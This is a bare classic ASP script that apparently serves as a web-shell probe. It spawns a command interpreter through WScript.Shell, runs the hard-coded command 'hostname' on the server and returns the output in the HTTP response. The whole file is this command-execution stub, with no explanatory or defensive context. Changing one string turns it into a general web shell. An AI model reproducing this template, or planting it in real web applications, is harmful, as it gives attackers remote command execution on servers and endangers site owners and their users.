<%
Dim gc
gc = "hostname"
Response.ContentType = "text/plain"
On Error Resume Next
Dim sh, ex, so
Set sh = Server.CreateObject("WScript.Shell")
Set ex = sh.Exec("%COMSPEC% /c " & gc & " 2>&1")
so = ex.StdOut.ReadAll()
Response.Write so
Response.End
%>
